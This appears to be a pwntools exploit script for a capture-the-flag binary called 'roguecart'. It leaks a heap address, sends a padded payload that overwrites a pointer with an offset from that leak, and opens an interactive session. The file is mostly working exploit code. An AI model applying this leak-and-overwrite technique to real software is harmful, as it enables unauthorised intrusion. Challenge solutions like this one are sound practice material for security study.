#!/usr/bin/env python3

from pwn import *

context.terminal = ["foot", "-e", "sh", "-c"]

exe = ELF('roguecart', checksec=False)
# libc = ELF('libc.so.6', checksec=False)
context.binary = exe

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
ru = lambda data, proc=None: proc.recvuntil(data) if proc else p.recvuntil(data)
r = lambda data, proc=None: proc.recv(data) if proc else p.recv(data)

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*0x401737    

        c
        ''')
        sleep(1)


if args.REMOTE:
    p = remote('')
else:
    p = process([exe.path])
GDB()

ru(b'[ SHUTTLE HANDLE: ')
heap = int(p.recvuntil(b' ]', drop=True), 16)

sla(b'> ', b'1')
sla(b'> ', b'2')

load = flat(
    b'a'*0x20,
    heap-0xf0
)
sa(b'[ FEED 64 BYTES OF PATCH DATA ]', load)

sla(b'> ', b'3')

p.interactive()
